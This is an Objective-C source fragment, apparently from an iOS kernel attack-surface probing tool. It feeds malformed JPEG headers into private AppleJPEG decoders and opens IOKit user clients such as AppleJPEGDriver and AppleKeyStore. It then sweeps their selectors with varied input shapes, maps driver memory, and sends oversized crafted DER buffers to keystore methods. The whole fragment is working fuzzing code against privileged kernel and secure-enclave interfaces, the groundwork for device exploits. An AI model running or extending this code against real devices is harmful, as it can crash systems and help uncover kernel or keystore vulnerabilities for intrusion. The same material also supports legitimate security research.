        UIImage *jpgImg = jpgData ? [UIImage imageWithData:jpgData] : nil;
        CGSize jpgSz = jpgImg ? jpgImg.size : CGSizeZero;
        typedef void *(*KPAJDecCreateFn)(const void *opts);
        typedef int (*KPAJDecOpenMemFn)(void *dec, const uint8_t *buf, size_t len);
        typedef int (*KPAJDecDestroyFn)(void *dec);
        KPAJDecCreateFn fnAjCreate = (KPAJDecCreateFn)dlsym(ajFw, "applejpeg_decode_create");
        KPAJDecOpenMemFn fnAjOpenMem = (KPAJDecOpenMemFn)dlsym(ajFw, "applejpeg_decode_open_mem");
        KPAJDecDestroyFn fnAjDestroy = (KPAJDecDestroyFn)dlsym(ajFw, "applejpeg_decode_destroy");
        void *ajDec = fnAjCreate ? fnAjCreate(NULL) : NULL;
        int ajOm = (ajDec && fnAjOpenMem && jpgData.length > 0) ? fnAjOpenMem(ajDec, (const uint8_t *)jpgData.bytes, jpgData.length) : -1;
        if (ajDec && fnAjDestroy) fnAjDestroy(ajDec);

        // Force full AppleJPEG decode via CGImage bitmap render (triggers AppleJPEGDriver hardware decode path safely)
        int ajCgDrawOk = 0;
        if (jpgImg && jpgImg.CGImage) {
            CGColorSpaceRef dcs = CGColorSpaceCreateDeviceRGB();
            if (dcs) {
                uint8_t *dpx = (uint8_t *)calloc(1, 64 * 64 * 4);
                if (dpx) {
                    CGContextRef dctx = CGBitmapContextCreate(dpx, 64, 64, 8, 64 * 4, dcs, kCGImageAlphaPremultipliedLast);
                    if (dctx) {
                        CGContextDrawImage(dctx, CGRectMake(0, 0, 64, 64), jpgImg.CGImage);
                        ajCgDrawOk = (dpx[3] == 0xff) ? 1 : 2;
                        CGContextRelease(dctx);
                    }
                    free(dpx);
                }
                CGColorSpaceRelease(dcs);
            }
        }

        // Mutate SOF0 dimensions (65535x1, 1x65535, 17x17) -> applejpeg_decode_open_mem + UIImage/CGContextDrawImage boundary (27.3 ajpeg_drv_set_image_boundary)
        int ajSofWideOm = -1, ajSofTallOm = -1, ajSofOddOm = -1, ajSofOddUi = 0;
        if (jpgData.length > 32 && fnAjCreate && fnAjOpenMem && fnAjDestroy) {
            const uint16_t dims[3][2] = { { 65535, 1 }, { 1, 65535 }, { 17, 17 } };
            int omRes[3] = { -1, -1, -1 };
            for (int di = 0; di < 3; di++) {
                NSMutableData *mut = [jpgData mutableCopy];
                uint8_t *mb = (uint8_t *)mut.mutableBytes;
                size_t mlen = mut.length;
                for (size_t off = 2; off + 9 < mlen; off++) {
                    if (mb[off] == 0xff && (mb[off + 1] == 0xc0 || mb[off + 1] == 0xc2)) {
                        uint16_t h = dims[di][1], w = dims[di][0];
                        mb[off + 5] = (uint8_t)(h >> 8);
                        mb[off + 6] = (uint8_t)(h & 0xff);
                        mb[off + 7] = (uint8_t)(w >> 8);
                        mb[off + 8] = (uint8_t)(w & 0xff);
                        break;
                    }
                }
                void *d2 = fnAjCreate(NULL);
                if (d2) {
                    omRes[di] = fnAjOpenMem(d2, (const uint8_t *)mut.bytes, mut.length);
                    fnAjDestroy(d2);
                }
                UIImage *mutUi = [UIImage imageWithData:mut];
                if (di == 2 && mutUi && mutUi.CGImage) {
                    CGColorSpaceRef ocs = CGColorSpaceCreateDeviceRGB();
                    if (ocs) {
                        uint8_t *opx = (uint8_t *)calloc(1, 32 * 32 * 4);
                        if (opx) {
                            CGContextRef octx = CGBitmapContextCreate(opx, 17, 17, 8, 17 * 4, ocs, kCGImageAlphaPremultipliedLast);
                            if (octx) {
                                CGContextDrawImage(octx, CGRectMake(0, 0, 17, 17), mutUi.CGImage);
                                ajSofOddUi = 1;
                                CGContextRelease(octx);
                            }
                            free(opx);
                        }
                        CGColorSpaceRelease(ocs);
                    }
                }
            }
            ajSofWideOm = omRes[0]; ajSofTallOm = omRes[1]; ajSofOddOm = omRes[2];
        }
        int ajImgIoOk = 0, ajImgIoOddOk = 0;
        void *iioFw = dlopen("/System/Library/Frameworks/ImageIO.framework/ImageIO", RTLD_LAZY);
        if (iioFw && jpgData.length > 32) {
            typedef const void *(*KPCGImgSrcDataFn)(CFDataRef, CFDictionaryRef);
            typedef CGImageRef (*KPCGImgSrcAtIdxFn)(const void *, size_t, CFDictionaryRef);
            KPCGImgSrcDataFn fnSrcData = (KPCGImgSrcDataFn)dlsym(iioFw, "CGImageSourceCreateWithData");
            KPCGImgSrcAtIdxFn fnSrcImg = (KPCGImgSrcAtIdxFn)dlsym(iioFw, "CGImageSourceCreateImageAtIndex");
            if (fnSrcData && fnSrcImg) {
                NSDictionary *iioOpts = @{ @"kCGImageSourceShouldCacheImmediately": @YES };
                const void *s0 = fnSrcData((__bridge CFDataRef)jpgData, (__bridge CFDictionaryRef)iioOpts);
                if (s0) {
                    CGImageRef g0 = fnSrcImg(s0, 0, (__bridge CFDictionaryRef)iioOpts);
                    if (g0) { ajImgIoOk = 1; CGImageRelease(g0); }
                    CFRelease(s0);
                }
                NSMutableData *mutOdd = [jpgData mutableCopy];
                uint8_t *mb2 = (uint8_t *)mutOdd.mutableBytes;
                for (size_t off = 2; off + 9 < mutOdd.length; off++) {
                    if (mb2[off] == 0xff && (mb2[off + 1] == 0xc0 || mb2[off + 1] == 0xc2)) {
                        mb2[off + 5] = 0; mb2[off + 6] = 17; mb2[off + 7] = 0; mb2[off + 8] = 17;
                        break;
                    }
                }
                const void *s1 = fnSrcData((__bridge CFDataRef)mutOdd, (__bridge CFDictionaryRef)iioOpts);
                if (s1) {
                    CGImageRef g1 = fnSrcImg(s1, 0, (__bridge CFDictionaryRef)iioOpts);
                    if (g1) { ajImgIoOddOk = 1; CGImageRelease(g1); }
                    CFRelease(s1);
                }
            }
        }
        [report appendFormat:@"  AppleJPEG probe: uiImg=%d(%.0fx%.0f,len=%lu,cg=%d) dec=(h=%d,om=%d) sof=(w65k=%d,h65k=%d,odd=%d/%d) imgio=(%d/%d) cstrs=[%@]\n",
         jpgImg != nil, jpgSz.width, jpgSz.height, (unsigned long)jpgData.length, ajCgDrawOk,
         ajDec != NULL, ajOm,
         ajSofWideOm, ajSofTallOm, ajSofOddOm, ajSofOddUi, ajImgIoOk, ajImgIoOddOk,
         ajCStrings.count ? [ajCStrings componentsJoinedByString:@"|"] : @"none"];
    } else {
        [report appendString:@"  AppleJPEG.framework: UNAVAILABLE\n"];
    }

    // 4) AppleJPEGDriver t=0..2 mapMemory + structured selector sweep (16..512B)
    CFMutableDictionaryRef jpgMatch = io->matching("AppleJPEGDriver");
    kp_io_service_t jpgSvc = jpgMatch ? io->getMatchingService(0, jpgMatch) : 0;
    kp_io_connect_t jpgConn = 0;
    if (jpgSvc && io->serviceOpen(jpgSvc, mach_task_self(), 0, &jpgConn) == KERN_SUCCESS && jpgConn) {
        NSMutableArray<NSString *> *jpgMaps = [NSMutableArray array];
        if (io->mapMemory) {
            for (uint32_t mt = 0; mt <= 8; mt++) {
                mach_vm_address_t ma = 0; mach_vm_size_t ms = 0;
                kern_return_t mkr = io->mapMemory(jpgConn, mt, mach_task_self(), &ma, &ms, 1);
                if (mkr == KERN_SUCCESS && ma) {
                    [jpgMaps addObject:[NSString stringWithFormat:@"t%u=0x%llx(%lluB)", mt, (unsigned long long)ma, (unsigned long long)ms]];
                    if (io->unmapMemory) io->unmapMemory(jpgConn, mt, mach_task_self(), ma);
                } else if (mkr != (kern_return_t)0xe00002c7 && mkr != (kern_return_t)0xe00002c2) {
                    [jpgMaps addObject:[NSString stringWithFormat:@"t%u=0x%x", mt, mkr]];
                }
            }
        }
        NSMutableArray<NSString *> *jpgHits = [NSMutableArray array];
        uint8_t jpgIn[2048] = {0};
        if (liveSid) memcpy(jpgIn, &liveSid, sizeof(liveSid));
        size_t jpgSzs[] = { 8, 16, 24, 32, 48, 64, 96, 128, 192, 256, 320, 384, 512, 768, 1024, 1536, 2048 };
        for (uint32_t sel = 0; sel <= 16; sel++) {
            BOOL hit = NO;
            for (uint32_t scCnt = 1; scCnt <= 4 && !hit; scCnt++) {
                uint64_t jSc[4] = { (uint64_t)liveSid, 0, 0, 0 };
                uint64_t jOut[2] = {0}; uint32_t joc = 2;
                kern_return_t r = io->callMethod(jpgConn, sel, jSc, scCnt, NULL, 0, jOut, &joc, NULL, NULL);
                if (r != (kern_return_t)0xe00002c7 && r != (kern_return_t)0xe00002c2) {
                    [jpgHits addObject:[NSString stringWithFormat:@"%u(%usc)=0x%x(oc=%u)", sel, scCnt, r, joc]];
                    hit = YES;
                }
            }
            for (size_t si = 0; si < sizeof(jpgSzs) / sizeof(jpgSzs[0]) && !hit; si++) {
                uint8_t jOutSt[256] = {0}; size_t jOst = sizeof(jOutSt);
                kern_return_t r = io->callMethod(jpgConn, sel, NULL, 0, jpgIn, jpgSzs[si], NULL, NULL, jOutSt, &jOst);
                if (r != (kern_return_t)0xe00002c7 && r != (kern_return_t)0xe00002c2) {
                    [jpgHits addObject:[NSString stringWithFormat:@"%u(st%zu)=0x%x(ost=%zu)", sel, jpgSzs[si], r, jOst]];
                    hit = YES;
                }
            }
        }
        [report appendFormat:@"  AppleJPEGDriver t=0: map=[%@] hits(0..16)=[%@]\n",
         jpgMaps.count ? [jpgMaps componentsJoinedByString:@","] : @"none",
         jpgHits.count ? [jpgHits componentsJoinedByString:@","] : @"none"];
        io->serviceClose(jpgConn);
    }
    if (jpgSvc) io->objectRelease(jpgSvc);

    // 4B) Bidirectional IOConnectAddClient matrix across open UserClients <-> IOSurfaceRoot
    [KPLog.shared append:@"[iokit.selectors] IOConnectAddClient matrix start"];
    if (io->addClient) {
        const char *clientPairs[] = { "AppleM2ScalerCSCDriver", "IOMobileFramebuffer", "AppleJPEGDriver" };
        CFMutableDictionaryRef srM3 = io->matching("IOSurfaceRoot");
        kp_io_service_t srS3 = srM3 ? io->getMatchingService(0, srM3) : 0;
        kp_io_connect_t srC3 = 0;
        NSMutableArray<NSString *> *acOut = [NSMutableArray array];
        if (srS3 && io->serviceOpen(srS3, mach_task_self(), 0, &srC3) == KERN_SUCCESS && srC3) {
            for (size_t pi = 0; pi < sizeof(clientPairs) / sizeof(clientPairs[0]); pi++) {
                CFMutableDictionaryRef pm = io->matching(clientPairs[pi]);
                kp_io_service_t ps = pm ? io->getMatchingService(0, pm) : 0;
                kp_io_connect_t pc = 0;
                if (ps && io->serviceOpen(ps, mach_task_self(), 0, &pc) == KERN_SUCCESS && pc) {
                    kern_return_t a2s = io->addClient(pc, srC3);
                    kern_return_t s2a = io->addClient(srC3, pc);
                    [acOut addObject:[NSString stringWithFormat:@"%s(->sr=0x%x,sr->=0x%x)", clientPairs[pi], a2s, s2a]];
                    io->serviceClose(pc);
                }
                if (ps) io->objectRelease(ps);
            }
            io->serviceClose(srC3);
        }
        if (srS3) io->objectRelease(srS3);
        [report appendFormat:@"  IOConnectAddClient(matrix): [%@]\n", [acOut componentsJoinedByString:@", "]];
    }

    // 4C) AppleKeyStore container reachability, ucType sweep & expanded selector/shape map (0..159)
    [KPLog.shared setBreadcrumb:@"iokit:applekeystore"];
    {
        CFMutableDictionaryRef aksMatch = io->matching("AppleKeyStore");
        kp_io_service_t aksSvc = aksMatch ? io->getMatchingService(0, aksMatch) : 0;
        kp_io_connect_t aksConn = 0;
        kern_return_t aksOpen = aksSvc ? io->serviceOpen(aksSvc, mach_task_self(), 0, &aksConn) : (kern_return_t)0xe00002f0;
        kern_return_t aksSel0 = (kern_return_t)0xe00002bd, aksSel2 = (kern_return_t)0xe00002bd, aksSel10 = (kern_return_t)0xe00002bd, aksSel147 = (kern_return_t)0xe00002bd;
        kern_return_t s31Kr = (kern_return_t)0xe00002bd;
        size_t s31OutSz = 0, s31Nz = 0;
        uint64_t s31Q0 = 0, s31Q1 = 0;
        NSMutableArray<NSString *> *aksUcTypes = [NSMutableArray array];
        NSMutableArray<NSString *> *aksMapHits = [NSMutableArray array];
        NSMutableArray<NSString *> *aksSelHits = [NSMutableArray array];
        NSMutableArray<NSString *> *aksUcSelHits = [NSMutableArray array];
        NSMutableArray<NSString *> *aksT1Out = [NSMutableArray array];
        NSMutableArray<NSString *> *s31Swp = [NSMutableArray array];
        if (aksSvc) {
            for (uint32_t ut = 0; ut <= 8; ut++) {
                kp_io_connect_t uC = 0;
                kern_return_t ukr = io->serviceOpen(aksSvc, mach_task_self(), ut, &uC);
                if (ukr == KERN_SUCCESS && uC) {
                    [aksUcTypes addObject:[NSString stringWithFormat:@"t%u=0x0", ut]];
                    if (ut >= 1 && ut <= 8) {
                        const uint32_t ucProbeSels[] = { 0, 1, 16, 17, 31, 35, 54 };
                        for (uint32_t us = 0; us < 64 && aksUcSelHits.count < 48; us++) {
                            uint64_t uo[4] = {0}; uint32_t uoc = 4;
                            kern_return_t ur0 = io->callMethod(uC, us, NULL, 0, NULL, 0, uo, &uoc, NULL, NULL);
                            if (ur0 != (kern_return_t)0xe00002c1 && ur0 != (kern_return_t)0xe00002c7 && ur0 != (kern_return_t)0xe00002e2 && ur0 != (kern_return_t)0xe00002c2) {
                                [aksUcSelHits addObject:[NSString stringWithFormat:@"t%u.s%u=0x%x(0x%llx)", ut, us, ur0, uo[0]]];
                            }
                        }
                        for (size_t ui = 0; ui < sizeof(ucProbeSels) / sizeof(ucProbeSels[0]) && aksUcSelHits.count < 64; ui++) {
                            uint32_t usel = ucProbeSels[ui];
                            uint64_t usc = 0; uint32_t uin32 = 0;
                            uint8_t uout[256] = {0}; size_t uosz = sizeof(uout);
                            kern_return_t urm = io->callMethod(uC, usel, &usc, 1, &uin32, sizeof(uin32), NULL, NULL, uout, &uosz);
                            if (urm != (kern_return_t)0xe00002c1 && urm != (kern_return_t)0xe00002c7 && urm != (kern_return_t)0xe00002e2 && urm != (kern_return_t)0xe00002c2 && urm != (kern_return_t)0xe00002e6) {
                                [aksUcSelHits addObject:[NSString stringWithFormat:@"t%u.s%u(m)=0x%x(o%zu)", ut, usel, urm, uosz]];
                                if (ut == 1 && (usel == 17 || usel == 35 || usel == 31)) {
                                    uint64_t uq0 = 0, uq1 = 0;
                                    if (uosz >= 8) memcpy(&uq0, uout, 8);
                                    if (uosz >= 16) memcpy(&uq1, uout + 8, 8);
                                    [aksT1Out addObject:[NSString stringWithFormat:@"s%u(o%zu,q=[0x%llx,0x%llx])", usel, uosz, uq0, uq1]];
                                }
                            }
                        }
                        if (ut == 1) {
                            const size_t t1DerSzs[] = { 4096, 16384, 65536 };
                            for (size_t tdi = 0; tdi < sizeof(t1DerSzs) / sizeof(t1DerSzs[0]); tdi++) {
                                size_t tdSz = t1DerSzs[tdi];
                                uint8_t *tDer = (uint8_t *)calloc(1, tdSz);
                                if (tDer) {
                                    tDer[0] = 0x30;
                                    if (tdSz <= 128) {
                                        tDer[1] = (uint8_t)(tdSz - 2);
                                    } else if (tdSz <= 65535 + 4) {
                                        size_t inner = tdSz - 4;
                                        tDer[1] = 0x82;
                                        tDer[2] = (uint8_t)((inner >> 8) & 0xff);
                                        tDer[3] = (uint8_t)(inner & 0xff);
                                    } else {
                                        size_t inner = tdSz - 5;
                                        tDer[1] = 0x83;
                                        tDer[2] = (uint8_t)((inner >> 16) & 0xff);
                                        tDer[3] = (uint8_t)((inner >> 8) & 0xff);
                                        tDer[4] = (uint8_t)(inner & 0xff);
                                    }
                                    uint64_t tSc = 0; uint8_t tOut[256] = {0}; size_t tOut17 = sizeof(tOut), tOut35 = sizeof(tOut);
                                    kern_return_t tk17 = io->callMethod(uC, 17, &tSc, 1, tDer, tdSz, NULL, NULL, tOut, &tOut17);
                                    kern_return_t tk35 = io->callMethod(uC, 35, &tSc, 1, tDer, tdSz, NULL, NULL, tOut, &tOut35);
                                    [aksT1Out addObject:[NSString stringWithFormat:@"t1der%zu(17=0x%x/o%zu,35=0x%x/o%zu)", tdSz, tk17, tOut17, tk35, tOut35]];
                                    free(tDer);
                                }
                            }
                        }
                        if (ut == 1 && io->mapMemory) {
                            for (uint32_t umt = 0; umt <= 4; umt++) {
                                mach_vm_address_t uma = 0; mach_vm_size_t ums = 0;
                                kern_return_t umkr = io->mapMemory(uC, umt, mach_task_self(), &uma, &ums, 1);
                                if (umkr == KERN_SUCCESS && uma) {
                                    [aksT1Out addObject:[NSString stringWithFormat:@"map%u=0x%llx(%lluB)", umt, (unsigned long long)uma, (unsigned long long)ums]];
                                    if (io->unmapMemory) io->unmapMemory(uC, umt, mach_task_self(), uma);
                                } else if (umkr != (kern_return_t)0xe00002c7 && umkr != (kern_return_t)0xe00002c2) {
                                    [aksT1Out addObject:[NSString stringWithFormat:@"map%u=0x%x", umt, umkr]];
                                }
                            }
                        }
                    }
                    io->serviceClose(uC);
                } else if (ukr != (kern_return_t)0xe00002c2 && ukr != (kern_return_t)0xe00002c7) {
                    [aksUcTypes addObject:[NSString stringWithFormat:@"t%u=0x%x", ut, ukr]];
                }
            }
        }
        if (aksOpen == KERN_SUCCESS && aksConn) {
            uint64_t aksOut = 0; uint32_t aksOutCnt = 1;
            aksSel0 = io->callMethod(aksConn, 0, NULL, 0, NULL, 0, &aksOut, &aksOutCnt, NULL, NULL);
            uint64_t s2In[6] = {0}; uint64_t s2Out = 0; uint32_t s2OutCnt = 1;
            aksSel2 = io->callMethod(aksConn, 2, s2In, 6, NULL, 0, &s2Out, &s2OutCnt, NULL, NULL);
            uint8_t s10Out[64] = {0}; size_t s10OutSz = sizeof(s10Out);
            aksSel10 = io->callMethod(aksConn, 10, NULL, 0, NULL, 0, NULL, NULL, s10Out, &s10OutSz);
            uint64_t s147Out = 0; uint32_t s147OutCnt = 1;
            aksSel147 = io->callMethod(aksConn, 147, NULL, 0, NULL, 0, &s147Out, &s147OutCnt, NULL, NULL);
            if (io->mapMemory) {
                for (uint32_t mt = 0; mt <= 2; mt++) {
                    mach_vm_address_t ma = 0; mach_vm_size_t ms = 0;
                    kern_return_t mkr = io->mapMemory(aksConn, mt, mach_task_self(), &ma, &ms, 1);
                    if (mkr == KERN_SUCCESS && ma) {
                        [aksMapHits addObject:[NSString stringWithFormat:@"t%u=0x%llx(%lluB)", mt, (unsigned long long)ma, (unsigned long long)ms]];
                        if (io->unmapMemory) io->unmapMemory(aksConn, mt, mach_task_self(), ma);
                    } else if (mkr != (kern_return_t)0xe00002c7 && mkr != (kern_return_t)0xe00002c2) {
                        [aksMapHits addObject:[NSString stringWithFormat:@"t%u=0x%x", mt, mkr]];
                    }
                }
            }
            uint8_t s31Out[256] = {0};
            s31OutSz = sizeof(s31Out);
            uint64_t s31Sc = 0; uint32_t s31In32 = 0;
            s31Kr = io->callMethod(aksConn, 31, &s31Sc, 1, &s31In32, sizeof(s31In32), NULL, NULL, s31Out, &s31OutSz);
            if (s31Kr == KERN_SUCCESS && s31OutSz >= 16) {
                memcpy(&s31Q0, s31Out, 8);
                memcpy(&s31Q1, s31Out + 8, 8);
            }
            if (s31Kr == KERN_SUCCESS) {
                for (size_t bi = 0; bi < s31OutSz && bi < sizeof(s31Out); bi++) {
                    if (s31Out[bi]) s31Nz++;
                }
                for (uint64_t scv = 1; scv <= 4; scv++) {
                    uint8_t so2[256] = {0}; size_t so2Sz = sizeof(so2);
                    uint32_t si2 = 0;
                    kern_return_t skr2 = io->callMethod(aksConn, 31, &scv, 1, &si2, sizeof(si2), NULL, NULL, so2, &so2Sz);
                    [s31Swp addObject:[NSString stringWithFormat:@"%llu=0x%x(o%zu)", scv, skr2, so2Sz]];
                }
            }
            // 27.0->27.2 AppleSEPKeyStore DER cache size sweep (sels 17, 35: 4B .. 64KiB)
            const size_t derSzs[] = { 4, 256, 1024, 4096, 8192, 16384, 32768, 65536 };
            for (size_t di = 0; di < sizeof(derSzs) / sizeof(derSzs[0]); di++) {
                size_t dSz = derSzs[di];
                uint8_t *derBuf = (uint8_t *)calloc(1, dSz);
                if (derBuf) {
                    derBuf[0] = 0x30;
                    if (dSz <= 128) {
                        derBuf[1] = (uint8_t)(dSz - 2);
                    } else if (dSz <= 65535 + 4) {
                        size_t inner = dSz - 4;
                        derBuf[1] = 0x82;
                        derBuf[2] = (uint8_t)((inner >> 8) & 0xff);
                        derBuf[3] = (uint8_t)(inner & 0xff);
                    } else {
                        size_t inner = dSz - 5;
                        derBuf[1] = 0x83;
                        derBuf[2] = (uint8_t)((inner >> 16) & 0xff);
                        derBuf[3] = (uint8_t)((inner >> 8) & 0xff);
                        derBuf[4] = (uint8_t)(inner & 0xff);
                    }
                    uint64_t dSc = 0; uint8_t dOut[256] = {0}; size_t dOutSz = sizeof(dOut);
                    kern_return_t dk17 = io->callMethod(aksConn, 17, &dSc, 1, derBuf, dSz, NULL, NULL, dOut, &dOutSz);
                    uint64_t dq0 = 0;
                    if (dk17 == KERN_SUCCESS && dOutSz >= 8) memcpy(&dq0, dOut, 8);
                    size_t dOut35Sz = sizeof(dOut);
                    kern_return_t dk35 = io->callMethod(aksConn, 35, &dSc, 1, derBuf, dSz, NULL, NULL, dOut, &dOut35Sz);
                    [aksT1Out addObject:[NSString stringWithFormat:@"der%zu(17=0x%x/o%zu/q=0x%llx,35=0x%x/o%zu)", dSz, dk17, dOutSz, dq0, dk35, dOut35Sz]];
                    free(derBuf);
                }
            }
            uint8_t aksInSt[256] = {0};
            const size_t aksStSzs[] = { 4, 8, 16, 24, 32, 48, 64, 128, 256 };
            for (uint32_t sel = 0; sel < 160; sel++) {
                uint64_t gOut[4] = {0}; uint32_t gCnt = 4;
                kern_return_t r0 = io->callMethod(aksConn, sel, NULL, 0, NULL, 0, gOut, &gCnt, NULL, NULL);
                if (r0 != (kern_return_t)0xe00002c1 && r0 != (kern_return_t)0xe00002c7 && r0 != (kern_return_t)0xe00002e2 && r0 != (kern_return_t)0xe00002c2) {
                    [aksSelHits addObject:[NSString stringWithFormat:@"%u(0)=0x%x(oc=%u,v=0x%llx/0x%llx)", sel, r0, gCnt, gOut[0], gOut[1]]];
                    continue;
                }
                BOOL matched = NO;
                for (uint32_t scN = 1; scN <= 4 && !matched; scN++) {
                    uint64_t scBuf[4] = {0}; uint64_t oSc[4] = {0}; uint32_t ocN = 4;
                    kern_return_t rN = io->callMethod(aksConn, sel, scBuf, scN, NULL, 0, oSc, &ocN, NULL, NULL);
                    if (rN != (kern_return_t)0xe00002c1 && rN != (kern_return_t)0xe00002c7 && rN != (kern_return_t)0xe00002e2 && rN != (kern_return_t)0xe00002c2) {
                        [aksSelHits addObject:[NSString stringWithFormat:@"%u(%usc)=0x%x(v=0x%llx)", sel, scN, rN, oSc[0]]];
                        matched = YES;
                    }
                }
                for (size_t si = 0; si < sizeof(aksStSzs) / sizeof(aksStSzs[0]) && !matched; si++) {
                    uint8_t oSt[256] = {0}; size_t oStSz = sizeof(oSt);
                    kern_return_t rs = io->callMethod(aksConn, sel, NULL, 0, aksInSt, aksStSzs[si], NULL, NULL, oSt, &oStSz);
                    if (rs != (kern_return_t)0xe00002c1 && rs != (kern_return_t)0xe00002c7 && rs != (kern_return_t)0xe00002e2 && rs != (kern_return_t)0xe00002c2) {
                        [aksSelHits addObject:[NSString stringWithFormat:@"%u(st%zu)=0x%x(o=%zu)", sel, aksStSzs[si], rs, oStSz]];
                        matched = YES;
                    }
                }
                if (!matched && aksSelHits.count < 36) {
                    const size_t mixSzs[] = { 4, 16, 32, 64 };
                    for (uint32_t msc = 1; msc <= 2 && !matched; msc++) {
                        uint64_t mScBuf[2] = {0};
                        for (size_t mi = 0; mi < sizeof(mixSzs) / sizeof(mixSzs[0]) && !matched; mi++) {
                            uint8_t oMix[256] = {0}; size_t oMixSz = sizeof(oMix);
                            kern_return_t rm = io->callMethod(aksConn, sel, mScBuf, msc, aksInSt, mixSzs[mi], NULL, NULL, oMix, &oMixSz);
                            if (rm != (kern_return_t)0xe00002c1 && rm != (kern_return_t)0xe00002c7 && rm != (kern_return_t)0xe00002e2 && rm != (kern_return_t)0xe00002c2) {
                                [aksSelHits addObject:[NSString stringWithFormat:@"%u(%usc+st%zu)=0x%x(o=%zu)", sel, msc, mixSzs[mi], rm, oMixSz]];
                                matched = YES;
                            }
                        }
                    }
                }
            }
            io->serviceClose(aksConn);
        }
        if (aksSvc) io->objectRelease(aksSvc);
        [report appendFormat:@"  AppleKeyStore t=0: open=0x%x sel0=0x%x sel2=0x%x sel10=0x%x sel147=0x%x s31=(0x%x,o=%zu,nz=%zu,q=[0x%llx,0x%llx],sw=[%@]) uc=[%@] ucHits=[%@] t1=[%@] map=[%@] hits=[%@]\n",
         aksOpen, aksSel0, aksSel2, aksSel10, aksSel147,
         s31Kr, s31OutSz, s31Nz, s31Q0, s31Q1,
         s31Swp.count ? [s31Swp componentsJoinedByString:@","] : @"none",
         aksUcTypes.count ? [aksUcTypes componentsJoinedByString:@","] : @"none",
         aksUcSelHits.count ? [aksUcSelHits componentsJoinedByString:@","] : @"none",
         aksT1Out.count ? [aksT1Out componentsJoinedByString:@","] : @"none",
         aksMapHits.count ? [aksMapHits componentsJoinedByString:@","] : @"none",
         aksSelHits.count ? [aksSelHits componentsJoinedByString:@","] : @"none"];
    }

    // 4D) Remaining openable HID/Sensor classes (t=2) + Audio/Skywalk/Security IORegistry match audit
    [KPLog.shared setBreadcrumb:@"iokit:hid_audio_extra"];
    {
        const char *openSensors[] = {
            "AppleSPUHIDDriver", "AppleSPUVD6287", "IOHIDEventDriver",
            "AppleSphinxProxHIDEventDriver", "AppleM68Buttons", "AppleARMPMUTempSensor",
            "AppleEmbeddedNVMeTemperatureSensor", "AHSTemperatureReporter"
        };
        NSMutableArray<NSString *> *sensorSummary = [NSMutableArray array];
        for (size_t si = 0; si < sizeof(openSensors) / sizeof(openSensors[0]); si++) {
            CFMutableDictionaryRef sm = io->matching(openSensors[si]);
            kp_io_service_t ss = sm ? io->getMatchingService(0, sm) : 0;
            if (!ss) {
                [sensorSummary addObject:[NSString stringWithFormat:@"%s=nf", openSensors[si]]];
                continue;
            }
            kp_io_connect_t sc = 0;
            kern_return_t okr = io->serviceOpen(ss, mach_task_self(), 2, &sc);
            if (okr == KERN_SUCCESS && sc) {
                NSMutableArray<NSString *> *sHits = [NSMutableArray array];
                for (uint32_t sel = 0; sel < 16 && sHits.count < 8; sel++) {
                    uint64_t oSc[4] = {0}; uint32_t oCnt = 4;
                    kern_return_t r0 = io->callMethod(sc, sel, NULL, 0, NULL, 0, oSc, &oCnt, NULL, NULL);
                    if (r0 != (kern_return_t)0xe00002c2 && r0 != (kern_return_t)0xe00002c7 && r0 != (kern_return_t)0xe00002c1) {
                        [sHits addObject:[NSString stringWithFormat:@"%u=0x%x(oc=%u,v=0x%llx)", sel, (unsigned)r0, oCnt, oCnt ? oSc[0] : 0ULL]];
                    } else {
                        uint64_t in1 = 0;
                        oCnt = 4;
                        kern_return_t r1 = io->callMethod(sc, sel, &in1, 1, NULL, 0, oSc, &oCnt, NULL, NULL);
                        if (r1 != (kern_return_t)0xe00002c2 && r1 != (kern_return_t)0xe00002c7 && r1 != (kern_return_t)0xe00002c1) {
                            [sHits addObject:[NSString stringWithFormat:@"%u(1sc)=0x%x(oc=%u,v=0x%llx)", sel, (unsigned)r1, oCnt, oCnt ? oSc[0] : 0ULL]];
                        }
                    }
                }
                mach_vm_address_t ma = 0; mach_vm_size_t ms = 0;
                kern_return_t mkr = io->mapMemory ? io->mapMemory(sc, 0, mach_task_self(), &ma, &ms, 1) : (kern_return_t)0xe00002c7;
                if (mkr == KERN_SUCCESS && ma && io->unmapMemory) io->unmapMemory(sc, 0, mach_task_self(), ma);
                [sensorSummary addObject:[NSString stringWithFormat:@"%s(m0=0x%x/0x%llx,hits=[%@])",
                                          openSensors[si], (unsigned)mkr, (unsigned long long)ms,
                                          sHits.count ? [sHits componentsJoinedByString:@","] : @"none"]];
                io->serviceClose(sc);
            } else {
                [sensorSummary addObject:[NSString stringWithFormat:@"%s=0x%x", openSensors[si], (unsigned)okr]];
            }
            io->objectRelease(ss);
        }
        const char *extraSvcs[] = {
            "AppleARMIISAudio", "IOAudio2Device", "AppleAOPAudio", "AppleEmbeddedAudio",
            "IOSkywalkLegacyEthernet", "AppleImage4", "AppleMobileApNonce", "IONVRAM",
            "CoreAnalyticsHub", "AppleNANDConfig"
        };
        NSMutableArray<NSString *> *extraOut = [NSMutableArray array];
        for (size_t ei = 0; ei < sizeof(extraSvcs) / sizeof(extraSvcs[0]); ei++) {
            CFMutableDictionaryRef em = io->matching(extraSvcs[ei]);
            kp_io_service_t es = em ? io->getMatchingService(0, em) : 0;
            if (!es) {
                [extraOut addObject:[NSString stringWithFormat:@"%s=nf", extraSvcs[ei]]];
                continue;
            }
            kp_io_connect_t ec = 0;
            kern_return_t ekr = io->serviceOpen(es, mach_task_self(), 0, &ec);
            if (ekr == KERN_SUCCESS && ec) {
                [extraOut addObject:[NSString stringWithFormat:@"%s=OPEN_OK", extraSvcs[ei]]];
                io->serviceClose(ec);
            } else {
                [extraOut addObject:[NSString stringWithFormat:@"%s=0x%x", extraSvcs[ei], (unsigned)ekr]];
            }
            io->objectRelease(es);
        }
        [report appendFormat:@"  HID/Sensor t=2 sweep: [%@]\n  Extra IORegistry match: [%@]\n",
         [sensorSummary componentsJoinedByString:@" | "],
         [extraOut componentsJoinedByString:@", "]];
    }

    if (liveSurf) CFRelease(liveSurf);

    [report appendString:@"\nVERDICT: IOKIT_SELECTORS_MAPPED\n"];
    return report;
}

@end
